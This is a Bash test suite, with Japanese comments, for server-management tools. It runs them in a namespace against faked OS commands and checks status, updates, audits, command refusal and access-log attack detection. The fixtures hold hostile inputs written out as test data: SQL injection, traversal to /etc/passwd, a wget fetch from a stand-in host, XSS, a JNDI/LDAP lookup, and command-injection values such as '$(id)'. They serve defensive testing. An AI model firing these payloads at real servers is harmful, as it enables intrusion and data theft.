#!/bin/bash
# サーバー側スクリプトの試験。root も本物の LAMP も要らない。
# 名前空間（unshare -rm）の中に / の重ね合わせを作り、OS の道具を偽物に替えて動かす。元のファイルには触れない。
#   wsl -d Ubuntu -- bash tests/linux/run.sh
set -uo pipefail
HERE=$(cd "$(dirname "$0")/../.." && pwd)
if [ "${1:-}" != inner ]; then exec unshare -rm bash "$HERE/tests/linux/run.sh" inner; fi

pass=0; fail=0
ok() { if [ "$2" = "$3" ]; then pass=$((pass+1)); else fail=$((fail+1)); echo "NG $1"; echo "   期待: $2"; echo "   実際: $3"; fi; }
has() { if grep -qxF -- "$2" <<< "$3"; then pass=$((pass+1)); else fail=$((fail+1)); echo "NG $1: 無い行: $2"; echo "$3" | head -40 | sed 's/^/   | /'; fi; }
hasnt() { if grep -qE -- "$2" <<< "$3"; then fail=$((fail+1)); echo "NG $1: あってはいけない: $2"; else pass=$((pass+1)); fi; }

W=$(mktemp -d); mount -t tmpfs t "$W"
newroot() { # $1 = 名前
  local d; R=$W/$1; mkdir -p "$R"/{proc,dev,tmp,root,srv,fake,home,run,var/log,var/run,usr/local/bin,usr/local/sbin}
  # WSL は /usr の下に固定のマウントを持ち、/ や /usr を丸ごとは重ねられない。要るフォルダーだけ重ねる
  for d in etc usr/bin usr/sbin; do
    mkdir -p "$R/$d" "$W/.o/$1/$d/u" "$W/.o/$1/$d/w"
    mount -t overlay o -o "lowerdir=/$d,upperdir=$W/.o/$1/$d/u,workdir=$W/.o/$1/$d/w" "$R/$d" || { echo "overlay を作れない: $d"; exit 1; }
  done
  for d in usr/lib usr/lib64 usr/share proc dev; do [ -d "/$d" ] && { mkdir -p "$R/$d"; mount --rbind "/$d" "$R/$d"; }; done
  for d in bin sbin lib lib64; do ln -s "usr/$d" "$R/$d"; done
  install -m 755 "$HERE/tools/lamp-priv" "$HERE/tools/lamp-upgrade" "$R/usr/local/sbin/"
  install -m 755 "$HERE/tools/lamp-ctl" "$R/usr/local/bin/"
  fake sudo 'shift; exec "$@"'
  # systemd 219 と同じく --value を知らない
  fake systemctl '
case "$*" in *--value*) echo "unrecognized option" >&2; exit 1;; esac
echo "systemctl $*" >> /fake/calls
case "$1" in
  show) p=$3; u=${4%.service}; [ "$2" = -p ] || exit 1
    f=/fake/units/$u; [ -e "$f" ] || { [ "$p" = LoadState ] && echo LoadState=not-found; [ "$p" = ActiveState ] && echo ActiveState=inactive; exit 0; }
    grep "^$p=" "$f";;
  list-unit-files) ls /fake/units | grep fpm | grep "php[0-9]" | sed "s/$/.service enabled/";;
  is-enabled) echo disabled; exit 1;;
  start|stop|restart|reload|reboot) exit 0;;
esac'
  mkdir -p "$R/fake/units"; : > "$R/fake/calls"
  fake curl 'case "$*" in *169.254*) printf 200;; *TRACE*) printf 405;; *"-D -"*) printf "HTTP/1.1 200 OK\r\nServer: Apache/2.4.62 (Linux)\r\n";; *) printf 200;; esac'
  # overlay の中では mysqladmin・sshd などが無いことがあるので偽物を置く
  fake mysqladmin 'exit 0'
  fake mariadb 'case "$*" in *"SELECT 1"*) echo 1;; *"SHOW COLUMNS"*) echo Password;; *"user='"''"'"*) echo 1;; *) echo 0;; esac'
  fake sshd 'printf "port 22\npasswordauthentication yes\npermitrootlogin no\n"'
}
fake() { rm -f "$R/usr/bin/$1" "$R/usr/sbin/$1"; printf '#!/bin/bash\n%s\n' "$2" > "$R/usr/bin/$1"; chmod 755 "$R/usr/bin/$1"; }
unit() { printf 'Id=%s.service\nLoadState=loaded\nActiveState=%s\nSubState=running\nUnitFileState=%s\n' "${4:-$1}" "$2" "$3" > "$R/fake/units/$1"; }
ctl() { chroot "$R" env -i SSH_ORIGINAL_COMMAND="$1" /usr/local/bin/lamp-ctl 2>&1; }

for f in lamp-ctl lamp-priv lamp-upgrade; do bash -n "$HERE/tools/$f" || fail=$((fail+1)); grep -q $'\r' "$HERE/tools/$f" && { echo "NG CRLF: $f"; fail=$((fail+1)); }; done
T=$'\t'

# ── Debian 系 ──
newroot deb
rm -f "$R/etc/os-release"; printf 'ID=ubuntu\nVERSION_ID="24.04"\nPRETTY_NAME="Ubuntu 24.04"\n' > "$R/etc/os-release"
unit apache2 active enabled; unit mariadb active disabled; unit mysql active disabled mariadb; unit php8.3-fpm active enabled; unit ssh active enabled
fake apache2ctl 'echo "Syntax OK"'; fake apache2 'echo "Server version: Apache/2.4.58 (Ubuntu)"'
fake php-fpm8.3 'exit 0'; fake php 'case "$*" in *-v*) echo "PHP 8.3.6 (cli)";; *display_errors*) printf 1;; *) printf "";; esac'
fake mariadbd 'echo "mariadbd  Ver 10.11.8-MariaDB"'
fake apt 'echo "Listing..."; echo "openssl/noble-updates,noble-security 3.0.13-0ubuntu3.5 amd64 [upgradable from: 3.0.13-0ubuntu3.4]"; echo "vim/noble-updates 2:9.1 amd64 [upgradable from: 2:9.0]"'
fake uname 'echo 6.8.0-1021-aws'; mkdir -p "$R/boot"; touch "$R"/boot/vmlinuz-6.8.0-{999,1021,1030}-aws "$R/boot/vmlinuz-6.8.0-2000-generic"
fake dpkg-query 'case "$*" in *linux-image-aws*) printf 6.8.0-1030.32;; *) printf "ii \tapache2\t2.4.58\nii \tbash\t5\n";; esac'
fake apt-get 'echo "apt-get $*" >> /fake/calls'; fake apt-mark 'echo ""'
mkdir -p "$R/etc/apache2/sites-enabled" "$R/srv/site/.git" "$R/srv/site/up" "$R/srv/site/phpMyAdmin"; chmod 777 "$R/srv/site/up"; touch "$R/srv/site/.env" "$R/srv/site/dump.sql"
printf '# DocumentRoot /nope\n  DocumentRoot "/srv/site"\n  Options Indexes FollowSymLinks\n  SSLCertificateFile /srv/c.crt\n' > "$R/etc/apache2/sites-enabled/a.conf"
openssl req -x509 -newkey rsa:2048 -nodes -days 10 -subj /CN=t -keyout /dev/null -out "$R/srv/c.crt" 2>/dev/null

o=$(ctl status)
has deb "format${T}lamp-ctl/1" "$o"; has deb "svc${T}apache2${T}active${T}running${T}enabled" "$o"
has deb "svc${T}mariadb${T}active${T}running${T}disabled" "$o"; hasnt "別名 mysql はまとめる" "^svc${T}mysql" "$o"; hasnt "ssh は対象外" "^svc${T}ssh" "$o"
has deb "svc${T}php8.3-fpm${T}active${T}running${T}enabled" "$o"; has deb "conf${T}apache2${T}ok${T}" "$o"; has deb "db.ping${T}ok" "$o"; has deb "php.version${T}8.3.6" "$o"
o=$(ctl updates)
has upd "upg${T}openssl${T}3.0.13-0ubuntu3.4${T}3.0.13-0ubuntu3.5${T}security" "$o"; has upd "upg${T}vim${T}2:9.0${T}2:9.1${T}-" "$o"; has upd "refresh${T}ok" "$o"
has upd "kernel.running${T}6.8.0-1021-aws" "$o"; has upd "kernel.newest${T}6.8.0-1030-aws" "$o"; has upd "kernel.pkg${T}linux-image-aws${T}6.8.0-1030.32" "$o"; has upd "pkg${T}apache2${T}2.4.58" "$o"
hasnt "apt には勧告の一覧が無い" '^adv' "$o"
o=$(ctl audit)
has audit "ssh.passwordauthentication${T}yes" "$o"; has audit "exposed${T}/srv/site/.git" "$o"; has audit "exposed${T}/srv/site/phpMyAdmin" "$o"; has audit "exposed${T}/srv/site/.env" "$o"; has audit "exposed${T}/srv/site/dump.sql" "$o"
has audit "writable${T}/srv/site${T}1" "$o"; has audit "apache.indexes${T}on" "$o"; has audit "apache.server${T}Apache/2.4.62 (Linux)" "$o"; has audit "ec2.imds${T}v1" "$o"
has audit "php.display_errors${T}on" "$o"; has audit "php.expose_php${T}off" "$o"; has audit "db.audit${T}ok" "$o"; has audit "db.anonymous${T}1" "$o"; hasnt "コメントは読まない" nope "$o"
e=$(grep "^cert" <<< "$o" | cut -f3); [ -n "$e" ] && [ "$e" != - ] && [ $(( (e - $(date +%s)) / 86400 )) -le 10 ]; ok "証明書の期限" 0 $?

: > "$R/fake/calls"
ok restart "result${T}ok${T}active" "$(ctl 'restart apache2')"; grep -q 'systemctl restart apache2.service' "$R/fake/calls"; ok "再起動を呼んだ" 0 $?
: > "$R/fake/calls"
fake apache2ctl 'echo "AH00526: Syntax error on line 3"; exit 1'
ok "設定が壊れていれば再起動しない" "result${T}configtest${T}AH00526: Syntax error on line 3" "$(ctl 'restart apache2')"
ok "同じく再読み込み" "result${T}configtest${T}AH00526: Syntax error on line 3" "$(ctl 'reload apache2')"
grep -qE 'systemctl (restart|reload)' "$R/fake/calls"; ok "systemctl を呼んでいない" 1 $?
ok "止めるのは検査なし" "result${T}ok${T}active" "$(ctl 'stop apache2')"
ok "無いサービス" "result${T}missing${T}httpd" "$(ctl 'restart httpd')"

# ── 拒否 ──
: > "$R/fake/calls"
for c in '' 'bash' 'status; id' 'status x' 'restart sshd' 'stop ssh' 'restart apache2 x' 'restart ../x' 'restart $(id)' 'reload mariadb' 'upgrade' 'upgrade foo' 'reboot now' 'poweroff' $'status\nid' $'restart apache2\nid' 'restart php8.3-fpm.service' '-h' 'configtest *' 'STATUS' 'weblog' 'weblog 1798000000' 'weblog 1798000000 x' 'weblog 1798000000 1798000000' 'weblog 1798000001 1798000000' 'weblog 1798000000 1798000001 1' 'weblog -1 1798000000' 'weblog 1798000000 17980000010' 'weblog /etc/shadow 1798000000'; do
  ok "拒否: $(printf %q "$c")" denied "$(ctl "$c")"
done
for a in 'restart sshd' 'upgrade x' 'x' 'status x' 'restart -H' 'weblog a b' 'weblog 1798000000 /etc/shadow'; do
  ok "lamp-priv だけでも拒否: $a" denied "$(chroot "$R" /usr/local/sbin/lamp-priv $a 2>&1)"
done
grep -qE 'systemctl (restart|stop|start|reload|reboot)' "$R/fake/calls"; ok "拒否のあいだ何も動かしていない" 1 $?

# ── 更新 ──
: > "$R/fake/calls"
ok upgrade "result${T}ok${T}started" "$(ctl 'upgrade security')"; grep -qxF 'systemctl start --no-block lamp-upgrade@security.service' "$R/fake/calls"; ok "ユニットを起こした" 0 $?
printf 'ActiveState=activating\n' > "$R/fake/units/lamp-upgrade@all"
for c in 'reboot' 'upgrade all' 'restart mariadb'; do ok "更新中は断る: $c" "result${T}busy${T}更新の途中" "$(ctl "$c")"; done
rm "$R/fake/units/lamp-upgrade@all"
ok reboot "result${T}ok${T}reboot" "$(ctl reboot)"
: > "$R/fake/calls"; chroot "$R" /usr/local/sbin/lamp-upgrade security; ok "lamp-upgrade の終了" 0 $?
c=$(cat "$R/fake/calls"); hasnt "セキュリティだけなら vim は入れない" vim "$c"; grep -q 'only-upgrade openssl$' <<< "$c"; ok "openssl を入れる" 0 $?
grep -q "^exit${T}0" "$R/var/log/lamp-upgrade.state"; ok "結果を残す" 0 $?

# ── Amazon Linux 系 ──
amzn() { # $1 名前 $2 版 $3 dnf|yum
  newroot "$1"; rm -f "$R/etc/os-release"; printf 'ID="amzn"\nVERSION_ID="%s"\nPRETTY_NAME="Amazon Linux %s"\n' "$2" "$2" > "$R/etc/os-release"
  for x in apt apt-get apt-mark apt-cache dpkg-query dnf yum apache2ctl apache2; do rm -f "$R/usr/bin/$x" "$R/usr/sbin/$x"; done
  unit httpd active enabled; unit php-fpm active enabled; unit mariadb active enabled
  fake apachectl 'echo "Syntax OK"'; fake httpd 'echo "Server version: Apache/2.4.62 (Amazon Linux)"'; fake php-fpm 'exit 0'
  fake uname 'echo 6.18.60-1.amzn.x86_64'
  fake rpm 'case "$*" in -qa*) printf "httpd\t2.4.62-1\nphp8.4\t8.4.1-1\nbash\t5\n";; *" -f "*) printf "kernel6.18-modules-extra\nkernel6.18\n";; *ARCH*kernel6.18) printf "6.18.60-1.amzn.x86_64\n6.18.62-9.amzn.x86_64\n6.18.62-10.amzn.x86_64\n";; *kernel6.18) printf "6.18.60-1.amzn\n6.18.62-10.amzn\n";; *system-release) echo 2023.12.20261127;; *) echo "1.0-1";; esac'
  fake "$3" 'echo "'"$3"' $*" >> /fake/calls
case "$*" in
  *check-update*) printf "\nhttpd.x86_64   2.4.63-1.amzn   amazonlinux\na-very-long-package-name-that-folds.noarch\n     1:2.0-1.amzn   amazonlinux\nObsoleting Packages\nfoo.x86_64 1 r\n"; exit 100;;
  *updateinfo*list*) [ -e /fake/noadv ] && exit 1; echo "ALAS-2026-1 important/Sec. httpd-2.4.63-1.amzn.x86_64"; echo "ALAS-2026-1 important/Sec. mod_ssl-1:2.4.63-1.amzn.x86_64"; echo "ALAS-2026-2 Low/Sec. a-very-long-package-name-that-folds-2.0-1.amzn.noarch"; echo "ALAS-2026-3 Unknown/Sec. vim-9.1-1.amzn.x86_64";;
  *updateinfo*info*) cat /fake/info;;
  *needs-restarting*) exit 1;; esac'
}
amzn al2023 2023 dnf
# dnf 4 の形。説明の中の CVE や Severity を拾わない
cat > "$R/fake/info" <<'E'
===============================================================================
  Amazon Linux 2023 - ALAS-2026-1: Important priority package update for httpd
===============================================================================
  Update ID: ALAS-2026-1
       Type: security
    Updated: 2026-12-01 00:00:00
       CVEs: CVE-2026-1111
           : CVE-2026-22222
Description: CVE-2026-9999 is mentioned here
           : CVE-2026-8888 too
           : Severity: low
   Severity: Important

===============================================================================
  Amazon Linux 2023 - ALAS-2026-2
===============================================================================
  Update ID: ALAS-2026-2
       CVEs: CVE-2026-3333
   Severity: Medium
E
o=$(ctl updates)
has al2023 "upg${T}httpd${T}1.0-1${T}2.4.63-1.amzn${T}security" "$o"; has al2023 "upg${T}a-very-long-package-name-that-folds${T}1.0-1${T}1:2.0-1.amzn${T}security" "$o"
hasnt al2023 'foo|^pkg.bash' "$o"; has al2023 "reboot.required${T}yes" "$o"; has al2023 "pkg${T}httpd${T}2.4.62-1" "$o"
grep -q 'releasever=latest.*check-update' "$R/fake/calls"; ok "版の固定を外して読む" 0 $?
has al2023 "adv.list${T}ok" "$o"; has al2023 "adv${T}ALAS-2026-1${T}important${T}httpd mod_ssl${T}CVE-2026-1111 CVE-2026-22222" "$o"
has al2023 "adv${T}ALAS-2026-2${T}medium${T}a-very-long-package-name-that-folds${T}CVE-2026-3333" "$o"; has "CVE の無い勧告" "adv${T}ALAS-2026-3${T}unknown${T}vim${T}-" "$o"; hasnt al2023 'CVE-2026-(9999|8888)' "$o"
has al2023 "kernel.pkg${T}kernel6.18${T}6.18.62-10.amzn" "$o"; has al2023 "kernel.newest${T}6.18.62-10.amzn.x86_64" "$o"; has al2023 "release.current${T}2023.12.20261127" "$o"
touch "$R/fake/noadv"; has "読めなければ ng" "adv.list${T}ng" "$(ctl updates)"
o=$(ctl status); has al2023 "svc${T}httpd${T}active${T}running${T}enabled" "$o"; has al2023 "conf${T}php-fpm${T}ok${T}" "$o"
: > "$R/fake/calls"; chroot "$R" /usr/local/sbin/lamp-upgrade all; grep -qxF 'dnf -y --refresh upgrade --releasever=latest' "$R/fake/calls"; ok "dnf の更新" 0 $?
amzn al2 2 yum
fake needs-restarting 'exit 0'
# yum 3 の形。Updated の後ろに改行が無い
printf '  Update ID : ALAS-2026-1\n    Release : \n       Type : security\n     Issued : 2026-11-01 00:00\n    Updated : 2026-12-01 00:00       CVEs : CVE-2026-1111\n\t    : CVE-2026-22222\nDescription : Package updates\n            : CVE-2026-9999\n   Severity : important\n' > "$R/fake/info"
o=$(ctl updates); has al2 "adv${T}ALAS-2026-1${T}important${T}httpd mod_ssl${T}CVE-2026-1111 CVE-2026-22222" "$o"; has al2 "pkg.manager${T}yum" "$o"; has al2 "reboot.required${T}no" "$o"; has al2 "upg${T}httpd${T}1.0-1${T}2.4.63-1.amzn${T}security" "$o"
: > "$R/fake/calls"; chroot "$R" /usr/local/sbin/lamp-upgrade security; grep -qxF 'yum -y update --security' "$R/fake/calls"; ok "yum の更新" 0 $?

# ── アクセスログ ──
newlog() { # $1 = 名前、$2 = awk
  newroot "$1"; rm -f "$R/etc/os-release"; printf 'ID=ubuntu\nVERSION_ID="24.04"\n' > "$R/etc/os-release"
  rm -f "$R/usr/bin/awk"; ln -s "$2" "$R/usr/bin/awk"
  mkdir -p "$R/var/log/apache2" "$R/srv/logs" "$R/etc/apache2/sites-enabled"
  printf 'CustomLog ${APACHE_LOG_DIR}/access.log combined\nCustomLog "/srv/logs/shop.log" vhost_combined\nCustomLog "|/usr/bin/x" combined\nCustomLog /srv/logs/../../etc/shadow x\n' > "$R/etc/apache2/sites-enabled/a.conf"
}
row() { printf '%s - - [%s] "%s" %s 10 "-" "%s"\n' "$1" "$2" "$3" "$4" "${5:-Mozilla/5.0}"; }
F=$(date -d '2026-12-30 00:00:00 +0900' +%s); G=$(date -d '2026-12-31 00:00:00 +0900' +%s); D='30/Dec/2026:12:00:00 +0900'
for aw in gawk mawk; do
  newlog "web$aw" "$aw"
  { row 192.0.2.1 "$D" 'GET / HTTP/1.1' 200; row 192.0.2.1 "$D" 'GET /search?q=union+station+select+shop HTTP/1.1' 200
    row 192.0.2.1 "$D" 'GET /item.php?a=1&id=5&order=desc HTTP/1.1' 200; row 192.0.2.1 "$D" "GET /s?q=rock+and+roll+it's HTTP/1.1" 200
    row 192.0.2.1 "$D" 'GET /.well-known/acme-challenge/x HTTP/1.1' 200; row 192.0.2.1 "$D" 'GET /phpMyAdmin/index.php?route=/table/sql&db=information_schema HTTP/1.1' 200
    row 192.0.2.1 "$D" 'GET /images/a.png HTTP/1.1' 200; row 192.0.2.1 "$D" '-' 408
    row 2001:db8::9 "$D" 'GET /p?id=1%27%20OR%201%3D1--&password=hunter2&x=1 HTTP/1.1' 200
    row 2001:db8::9 "$D" 'GET /p?id=1+UNION+ALL+SELECT+1,2 HTTP/1.1' 404
    row 2001:db8::9 "$D" 'GET /p?f=%252e%252e%252fetc%252fpasswd HTTP/1.1' 403
    row 2001:db8::9 "$D" 'GET /p?c=;wget+http://x/a HTTP/1.1' 404; row 2001:db8::9 "$D" 'GET /p?c=<script>alert(1)</script> HTTP/1.1' 404
    row 2001:db8::9 "$D" 'GET /.env HTTP/1.1' 200; row 2001:db8::9 "$D" 'GET /uploads/2026/z.php HTTP/1.1' 404
    row 2001:db8::9 "$D" 'GET /a HTTP/1.1' 404 'sqlmap/1.8 \"x\"'; row 2001:db8::9 "$D" 'GET /pma/ HTTP/1.1' 404; row 2001:db8::9 "$D" 'GET / HTTP/1.1' 200 '${jndi:ldap://x/a}'
    row 2001:db8::9 "$D" '\x16\x03\x01' 400; row 2001:db8::9 "$D" 'CONNECT x:443 HTTP/1.1' 405
    row 2001:db8::9 '29/Dec/2026:23:59:59 +0900' 'GET /.git/config HTTP/1.1' 200; row 2001:db8::9 '30/Dec/2026:15:00:00 +0000' 'GET /.git/config HTTP/1.1' 200
    row 192.0.2.7 '29/Dec/2026:15:00:00 +0000' 'GET /.git/HEAD HTTP/1.1' 404
    for i in $(seq 12); do row 192.0.2.8 "$D" 'POST /wp-login.php HTTP/1.1' 200; done
    echo 'こわれた行'; printf '{"json":1}'
  } > "$R/var/log/apache2/access.log"
  row 192.0.2.5 "$D" 'GET /backup.zip HTTP/1.1' 404 | gzip > "$R/var/log/apache2/access.log.2.gz"
  row 192.0.2.5 "$D" 'GET /old.sql HTTP/1.1' 404 > "$R/var/log/apache2/access.log.9"; touch -d '2026-12-01' "$R/var/log/apache2/access.log.9"
  echo broken > "$R/var/log/apache2/access.log.3.gz"
  echo "shop.example.com:443 $(row 192.0.2.6 "$D" 'GET /wp-config.php.bak HTTP/1.1' 404)" > "$R/srv/logs/shop.log"
  o=$(ctl "weblog $F $G"); E="ev${T}$((F+43200))${T}2001:db8::9"
  has "$aw" "web.done${T}ok" "$o"; has "$aw" "web.lines${T}35" "$o"; has "$aw" "web.unparsed${T}2" "$o"; has "$aw" "web.older${T}yes" "$o"; has "$aw" "web.oldest${T}$((F-1))" "$o"
  has "$aw 秘密の引数は伏せる" "$E${T}sqli${T}GET${T}200${T}10${T}-${T}/p?id=1%27%20OR%201%3D1--&password=***&x=1${T}Mozilla/5.0" "$o"; hasnt "$aw 伏せる" hunter2 "$o"
  has "$aw" "kind${T}sqli${T}2" "$o"; has "$aw 二重の符号化" "kind${T}traversal${T}1" "$o"; has "$aw" "kind${T}cmd${T}2" "$o"; has "$aw" "kind${T}xss${T}1" "$o"; has "$aw" "kind${T}shell${T}1" "$o"
  has "$aw" "kind${T}scanner${T}1" "$o"; has "$aw" "kind${T}admin${T}1" "$o"; has "$aw" "kind${T}bad${T}2" "$o"
  has "$aw 期間の外の .git は数えない" "kind${T}secret${T}4" "$o"; has "$aw 始まりの時刻は入る" "ev${T}$F${T}192.0.2.7${T}secret${T}GET${T}404${T}10${T}-${T}/.git/HEAD${T}Mozilla/5.0" "$o"
  has "$aw" "web.success${T}3" "$o"; has "$aw" "web.hits${T}15" "$o"; hasnt "$aw 普通のアクセスは出さない" '192\.0\.2\.1	' "$o"
  has "$aw ログインの繰り返し" "ip${T}192.0.2.8${T}12${T}0${T}12${T}0${T}$((F+43200))${T}$((F+43200))" "$o"; has "$aw" "ev${T}$((F+43200))${T}192.0.2.6${T}secret${T}GET${T}404${T}10${T}shop.example.com:443${T}/wp-config.php.bak${T}Mozilla/5.0" "$o"
  has "$aw 壊れた gz" "web.file${T}/var/log/apache2/access.log.3.gz${T}ng" "$o"; has "$aw" "web.file${T}/var/log/apache2/access.log.2.gz${T}ok" "$o"; hasnt "$aw 外は読まない" 'shadow|access.log.9' "$o"
done
has "ログが無い" "web.lines${T}0" "$(R=$W/deb; ctl "weblog $F $G")"

# ── 導入スクリプト（dotnet test が artifacts/ に書き出したもの）──
if [ -f "$HERE/artifacts/test-setup.sh" ]; then
  # 前の試験の道具を消し、スクリプトが自分で置くことを確かめる。持ち主の変更は名前空間の中ではできないので偽物にする
  R=$W/deb; : > "$R/fake/calls"; rm -f "$R"/usr/local/bin/lamp-* "$R"/usr/local/sbin/lamp-*; mount -t tmpfs t "$R/etc/systemd/system"; mount -t tmpfs t "$R/etc/sudoers.d"
  fake apache2ctl 'echo "Syntax OK"'
  fake sudo 'shift; if [ "$1" = -u ]; then shift 2; fi
if [ "$1" = -l ]; then [ "$2" = /usr/local/sbin/lamp-priv ]; exit; fi
exec "$@"'
  fake chown 'exit 0'; fake restorecon 'exit 0'; fake pkill 'exit 0'
  fake id 'if [ "$1" = -u ]; then echo 0; else [ -d "/home/$1" ]; fi'
  fake useradd 'mkdir -p /home/lamp-ops'; fake userdel 'rm -r /home/lamp-ops'
  fake install 'd=0; a=(); while [ $# -gt 0 ]; do case "$1" in -o|-g) shift 2;; -d) d=1; shift;; -m) m=$2; shift 2;; *) a+=("$1"); shift;; esac; done
if [ $d = 1 ]; then mkdir -p "${a[0]}"; else cat "${a[0]}" > "${a[1]}"; fi && chmod "$m" "${a[-1]}"'
  cp "$HERE"/artifacts/test-*.sh "$R/srv/"
  for i in 1 2; do o=$(chroot "$R" env -i PATH=/usr/bin:/usr/sbin bash /srv/test-setup.sh 2>&1); ok "導入 $i 回目" 0 $?; ok "導入 $i 回目の最後" 完了 "$(tail -1 <<< "$o")"; done
  [ "$fail" -eq 0 ] || echo "$o"
  ok "鍵は 1 行だけ" 1 "$(grep -c lamp-ctl "$R/home/lamp-ops/.ssh/authorized_keys")"
  for f in lamp-priv lamp-upgrade; do cmp -s "$HERE/tools/$f" "$R/usr/local/sbin/$f"; ok "置いた中身: $f" 0 $?; done
  o=$(chroot "$R" env -i PATH=/usr/bin:/usr/sbin bash /srv/test-remove.sh 2>&1); ok "取り除く" 取り除いた "$(tail -1 <<< "$o")"
  ls "$R"/usr/local/bin/lamp-ctl "$R/etc/sudoers.d/lamp-ops" "$R/home/lamp-ops" >/dev/null 2>&1; ok "残っていない" 2 $?
else echo "（導入スクリプトの試験は飛ばした。先に dotnet test を流す）"; fi

visudo -cf "$HERE/tools/lamp-ops.sudoers" >/dev/null 2>&1 || { cp "$HERE/tools/lamp-ops.sudoers" "$W/s"; chmod 440 "$W/s"; visudo -cf "$W/s" >/dev/null; }; ok sudoers 0 $?
echo "成功 $pass / 失敗 $fail"; [ "$fail" -eq 0 ]
